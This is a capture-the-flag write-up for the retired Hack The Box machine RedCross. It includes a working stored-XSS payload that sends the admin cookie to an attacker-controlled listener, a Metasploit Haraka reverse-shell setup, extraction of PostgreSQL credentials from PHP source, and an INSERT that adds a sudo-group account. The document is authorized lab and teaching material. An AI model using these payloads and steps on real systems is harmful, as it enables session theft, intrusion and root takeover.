---
title: "Hack The Box — RedCross"
summary: "RedCross chains stored XSS into an admin session, firewall access and Haraka code execution, then abuses PostgreSQL-backed NSS to gain sudo and root."
platform: "Hack The Box"
contentType: "machine"
publicationPolicy: "retired"
difficulty: "Medium"
os: "Linux"
solvedAt: 2026-12-06
publishedAt: 2026-12-06
tags:
  - stored-xss
  - session-hijacking
  - firewall
  - haraka
  - command-injection
  - postgresql
  - nss
  - pam
  - sudo
  - privilege-escalation
tools:
  - Nmap
  - curl
  - Python
  - Metasploit
  - PostgreSQL
  - OpenSSL
  - SSH
cves:
  - CVE-2016-1000282
htbUrl: "https://app.hackthebox.com/machines/RedCross"
cover: "/images/writeups/hackthebox/machines/redcross/cover.png"
coverAlt: "RedCross machine avatar with a red cross and orange circular border"
featured: false
draft: false
---

> This write-up documents an authorized Hack The Box lab. [RedCross was documented as retired in April 2019](https://0xrick.github.io/hack-the-box/redcross/), and [HTB permits solutions for retired Machines](https://help.hackthebox.com/en/articles/12325897-hack-the-box-platform-rules). Flag values, captured cookies, VPN addresses and discovered passwords are omitted. Generate and use fresh values in your own instance.

## Executive summary

The RedCross intranet accepts HTML in the callback field of its contact form. A stored XSS payload runs when an administrator reads the request and exposes the administrator's session cookie. That session also works on the IT admin panel, where a network-access form whitelists our VPN address. The newly reachable SMTP service is vulnerable to the Haraka attachment-plugin command injection, yielding a shell as Penelope. Finally, a readable PHP file reveals credentials for a PostgreSQL role that can insert operating-system accounts into a table used by NSS and PAM. Creating a new account whose primary group is sudo gives a direct path to root.

## Target information

| Item | Value |
| --- | --- |
| Target | RedCross |
| Platform | Hack The Box |
| Difficulty | Medium |
| Operating system | Linux |
| Publication policy | Retired; [contemporaneous retirement report](https://0xrick.github.io/hack-the-box/redcross/) |
| Solved | 6 December 2026 |
| Main weaknesses | Stored XSS, reusable cross-vhost session, Haraka command injection, readable database credentials, PostgreSQL-backed NSS/PAM account management |

Start your own retired instance and connect Kali to the HTB VPN. Replace the target address below with the address assigned to your instance. The callback address comes from the VPN interface:

~~~bash
TARGET_IP='YOUR_TARGET_IP'
ATTACKER_IP=$(ip -4 -o addr show tun0 | awk '{split($4, a, "/"); print a[1]}')
printf '%s intra.redcross.htb admin.redcross.htb redcross.htb\n' "$TARGET_IP" | sudo tee -a /etc/hosts
~~~

## Enumeration

### Find the intranet and its contact form

A full TCP scan initially showed SSH and Apache on ports 80 and 443:

~~~bash
nmap -Pn -sVC -p- "$TARGET_IP"
~~~

~~~text
22/tcp  open  ssh
80/tcp  open  http
443/tcp open  ssl/http
~~~

HTTP redirects to the HTTPS virtual host intra.redcross.htb. Its login page offers a contact form for requesting credentials. Inspect the forms rather than relying only on directory brute forcing: the application routes pages through the page query parameter.

~~~bash
curl -ks 'https://intra.redcross.htb/?page=login'
curl -ks 'https://intra.redcross.htb/?page=contact'
~~~

The contact form sends a POST to /pages/actions.php with four fields: subject, body, cback and action=contact. A harmless HTML tag was rejected in subject and body with the response “Oops! Someone is trying to do something nasty...”, but the same tag was accepted in cback. This difference identifies the field to test for stored XSS.

### Confirm stored XSS and capture the admin session

Run a simple HTTP listener on Kali in one terminal:

~~~bash
python3 -m http.server 8000 --bind 0.0.0.0
~~~

In another terminal, submit a callback payload. It makes a request back to Kali only if JavaScript executes in the reader's browser:

~~~bash
XSS="<img src=x onerror=\"new Image().src='http://$ATTACKER_IP:8000/cookie?value='+encodeURIComponent(document.cookie)\">"
curl -ksS --data-urlencode 'subject=Access request' --data-urlencode 'body=Please review this request' --data-urlencode "cback=$XSS" --data-urlencode 'action=contact' 'https://intra.redcross.htb/pages/actions.php'
~~~

The application replies “Contact request sent.” When the administrator views the request, the listener logs a GET to /cookie?value= followed by URL-encoded cookies. A 404 from Python's file server is expected: the request itself is the evidence. In this instance the cookie header exposed PHPSESSID because the session cookie lacked HttpOnly.

Copy the **complete** encoded value after value=, including the PHPSESSID name, and decode it locally:

~~~bash
python3 -c 'from urllib.parse import unquote; print(unquote(input("Complete encoded cookie value: ")))'
~~~

Store that entire decoded Cookie header in a shell variable without putting the value in command history:

~~~bash
RC_COOKIE=$(python3 -c 'from urllib.parse import unquote; print(unquote(input("Complete encoded cookie value: ")))')
~~~

The second command accepts the encoded value again and stores its decoded form. Check the session against the admin virtual host:

~~~bash
curl -ksSL -b "$RC_COOKIE" "https://admin.redcross.htb/" | sed 's/></>\n</g' | head -80
~~~

An authenticated response displays [[admin]] and links to User Management and Network Access. The PHP session was accepted across the intranet and admin virtual hosts.

## Initial access

### Open the network access rule

Use the admin panel's Network Access action to whitelist the current Kali VPN address:

~~~bash
curl -ksS -b "$RC_COOKIE" --data-urlencode "ip=$ATTACKER_IP" --data-urlencode 'action=Allow IP' 'https://admin.redcross.htb/pages/actions.php'
nmap -Pn -sT -p- --open "$TARGET_IP"
~~~

The panel reports that it executed iptables. The new scan shows FTP on 21, an initially unidentified service on 1025, and PostgreSQL on 5432, in addition to the original ports. The PostgreSQL socket is reachable, but its pg_hba.conf policy rejects direct connections from the Kali VPN address.

### Exploit the SMTP service on port 1025

Port 1025 serves Haraka SMTP. Its greeting may take longer than a five-second netcat timeout, so a short banner grab can misleadingly show only an open socket. Searchsploit identifies the Haraka attachment-plugin remote command execution issue:

~~~bash
searchsploit haraka
~~~

The Metasploit module exploits the same issue. Set the **singular rhost** option used by this module; RHOSTS does not populate it. Replace the angle-bracketed addresses inside Metasploit with the addresses of your own instance and VPN interface:

~~~text
msfconsole -q
use exploit/linux/smtp/haraka
set rhost <TARGET_IP>
set rport 1025
set email_from tester@redcross.htb
set email_to penelope@redcross.htb
set SRVHOST <ATTACKER_IP>
set SRVPORT 8080
set LHOST <ATTACKER_IP>
set LPORT 4444
set PAYLOAD linux/x64/shell_reverse_tcp
show options
run
~~~

Verify rhost and the callback addresses in show options before running. The module hosts a payload on Kali, sends a crafted message, and the target retrieves the payload over HTTP before connecting back to the handler. In my run Metasploit printed “Command shell session 1 opened” and then reported that the module exited abnormally. The shell still existed. Check for an active session before rerunning:

~~~text
sessions -l
sessions -i 1
~~~

Once interacting with the remote shell, verify the identity and locate the user flag. A raw command shell may not display a prompt:

~~~bash
id
whoami
pwd
ls -la /home/penelope
cat /home/penelope/user.txt
~~~

The shell runs as penelope (UID 1000) on the normal host filesystem. The flag command demonstrates the location; the flag value is intentionally omitted.

## Privilege escalation

### Link the web app, PostgreSQL and NSS

On the host, sudo requests a password for Penelope. A separate setuid-root utility, /opt/iptctl/iptctl, exists, but this path uses the database-backed identity configuration instead. Check the NSS sources and the sudo group:

~~~bash
grep -E '^(passwd|group|shadow):' /etc/nsswitch.conf
getent group sudo
~~~

~~~text
passwd:         compat pgsql systemd
group:          compat pgsql systemd
shadow:         compat pgsql
sudo:x:27:
~~~

The pgsql entries mean operating-system account and group lookups consult PostgreSQL. Read the admin PHP source for the database connection and its account-creation query:

~~~bash
grep -RniE 'pg_connect|passwd_table' /var/www/html/admin/pages 2>/dev/null
sed -n '114,130p' /var/www/html/admin/pages/actions.php
~~~

The adduser action connects locally to the unix database as unixusrmgr, hashes a generated password with crypt(), and inserts username, passwd, gid and homedir into passwd_table. The UI fixes gid to 1001, but the database role can insert a row with a different GID. Keep the discovered database password out of notes and screenshots. This command extracts it from the readable PHP source into a shell variable without printing it:

~~~bash
DB_PASS=$(grep -oE 'dbname=unix user=unixusrmgr password=[^"]+' /var/www/html/admin/pages/actions.php | head -n 1 | cut -d= -f3)
test -n "$DB_PASS" && echo 'Database credential located'
PGPASSWORD="$DB_PASS" psql -h 127.0.0.1 -U unixusrmgr -d unix -c '\d passwd_table'
~~~

The schema gives uid an automatic sequence default, requires gid and homedir, and defaults shell to /bin/bash. The local PostgreSQL connection works because it originates from the host, unlike the earlier attempt from Kali.

### Insert a sudo-group account

Choose a fresh temporary password for this lab account and hash it with OpenSSL. The INSERT follows the web application's column layout but sets gid to 27, the sudo group:

~~~bash
LOGIN_USER=rcsudo_lab
LOGIN_PASS=$(openssl rand -hex 8)
HASH=$(openssl passwd -1 "$LOGIN_PASS")
printf 'Save this temporary lab login: %s / %s\n' "$LOGIN_USER" "$LOGIN_PASS"
PGPASSWORD="$DB_PASS" psql -h 127.0.0.1 -U unixusrmgr -d unix -c "INSERT INTO passwd_table (username, passwd, gid, homedir) VALUES ('$LOGIN_USER', '$HASH', 27, '/tmp') RETURNING username, uid, gid, homedir;"
~~~

Save the generated username and password locally. On Kali, start a new SSH session using those values:

~~~bash
ssh -o PreferredAuthentications=password -o PubkeyAuthentication=no rcsudo_lab@"$TARGET_IP"
~~~

After entering the generated password, verify that id shows the new user with gid=27(sudo). Then use the same password when sudo prompts:

~~~bash
id
sudo -l
sudo -i
id
cat /root/root.txt
~~~

The final id should show UID 0. The root flag value is omitted.

## What did not work

- Appending ;id to the firewall's **Allow IP** field returned “ERR: Invalid IP Address format”. That endpoint did not provide the command execution used here.
- Boolean SQL payloads in the admin **adduser** and **del** actions did not produce SQL injection. Source review showed pg_prepare() and pg_execute() in those paths; this observation does not rule out SQL injection elsewhere in RedCross.
- Reusing a newly issued virtual-user password with the pre-existing local name penelope did not grant Penelope's SSH account. A fresh, uniquely named database account with sudo GID was the successful NSS/PAM route.
- The setuid iptctl utility and its unsafe interactive input handling are a separate exploitation path. This write-up did not use that binary for root.

## Attack path

1. Enumerate HTTPS and identify the intranet contact form.
2. Store JavaScript in the unfiltered cback field and capture the administrator's cookie.
3. Reuse the session on the IT admin virtual host and whitelist the Kali VPN address.
4. Exploit the newly reachable Haraka SMTP service to obtain a Penelope shell.
5. Read the admin PHP source and discover credentials for the PostgreSQL-backed NSS account table.
6. Insert a new account with sudo as its primary group, log in over SSH, and use sudo to become root.

## Lessons learned

- A weakly filtered field in a message reviewed by an administrator can cross an authentication boundary, especially when session cookies are script-readable and accepted across virtual hosts.
- Network whitelisting can expose an entirely different service set. Re-scan after access-control changes and verify unknown services before assuming their protocol.
- Database permissions that allow an application role to choose operating-system account attributes must be constrained. Here, the web form fixed GID 1001 while its database role could insert GID 27 directly.
- Tool output needs verification: a Metasploit module error did not imply the reverse-shell session had disappeared. The session list was the decisive check.

## References

- [Hack The Box: RedCross retirement report](https://0xrick.github.io/hack-the-box/redcross/)
- [Hack The Box platform publication rules](https://help.hackthebox.com/en/articles/12325897-hack-the-box-platform-rules)
- [Rapid7 Haraka SMTP command-injection module](https://www.rapid7.com/db/modules/exploit/linux/smtp/haraka/)
- [PHP pg_prepare documentation](https://www.php.net/manual/en/function.pg-prepare.php)
